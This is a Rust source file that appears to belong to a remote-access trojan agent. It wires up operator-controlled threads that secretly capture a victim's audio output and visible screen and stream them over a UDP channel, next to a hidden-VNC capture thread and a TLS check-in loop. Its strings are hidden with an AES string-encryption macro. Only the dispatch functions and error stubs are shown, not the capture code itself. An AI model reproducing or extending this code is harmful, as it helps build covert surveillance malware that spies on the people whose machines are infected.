// src/agent/media.rs
//
// BLUF: media producer threads for the fast channel. The operator can
// start two producers, each on its OWN OS thread, fully independent of
// the HVNC capture thread, the media UDP runtime, and the TLS checkin
// loop:
//
// "audio" - WASAPI loopback capture of the default render endpoint.
// Raw PCM s16le frames (20 ms) on fastchan stream 2.
// "screen" - GDI capture of the visible input desktop (what the user
// actually sees, unlike HVNC's hidden desktop), JPEG frames
// at ~2 fps on fastchan stream 1.
//
// Producers only run while the operator asked for them; they push into
// the shared fastchan queue and go idle-dropping when no UDP flow exists.

#[cfg(target_os = "windows")]
#[path = "media/imp.rs"]
mod imp;

#[cfg(not(target_os = "windows"))]
mod imp {
    // Non-Windows agents get honest errors, not fake success.
    // aes_str! expands to a relative `strcrypt_rt::decrypt` path, so the
    // import is needed even though the name looks unused.
    #[allow(unused_imports)]
    use crate::strcrypt_rt;
    use strcrypt::aes_str;

    pub fn start(kind: &str) -> Result<String, String> {
        Err(format!(
            "{}: {}",
            aes_str!("media producers are Windows-only"),
            kind
        ))
    }

    pub fn stop(kind: &str) -> Result<String, String> {
        Err(format!(
            "{}: {}",
            aes_str!("media producers are Windows-only"),
            kind
        ))
    }

    pub fn audio_helper_main() -> Result<(), Box<dyn std::error::Error>> {
        Err(aes_str!("media producers are Windows-only").into())
    }
}

/// Start a media producer thread ("audio" or "screen").
pub fn start(kind: &str) -> Result<String, String> {
    imp::start(kind)
}

/// Stop a media producer thread and join it.
pub fn stop(kind: &str) -> Result<String, String> {
    imp::stop(kind)
}

/// Entry point of the re-exec'd audio-capture child process (Windows).
/// Honest error stub on other platforms.
pub fn audio_helper_main() -> Result<(), Box<dyn std::error::Error>> {
    imp::audio_helper_main()
}
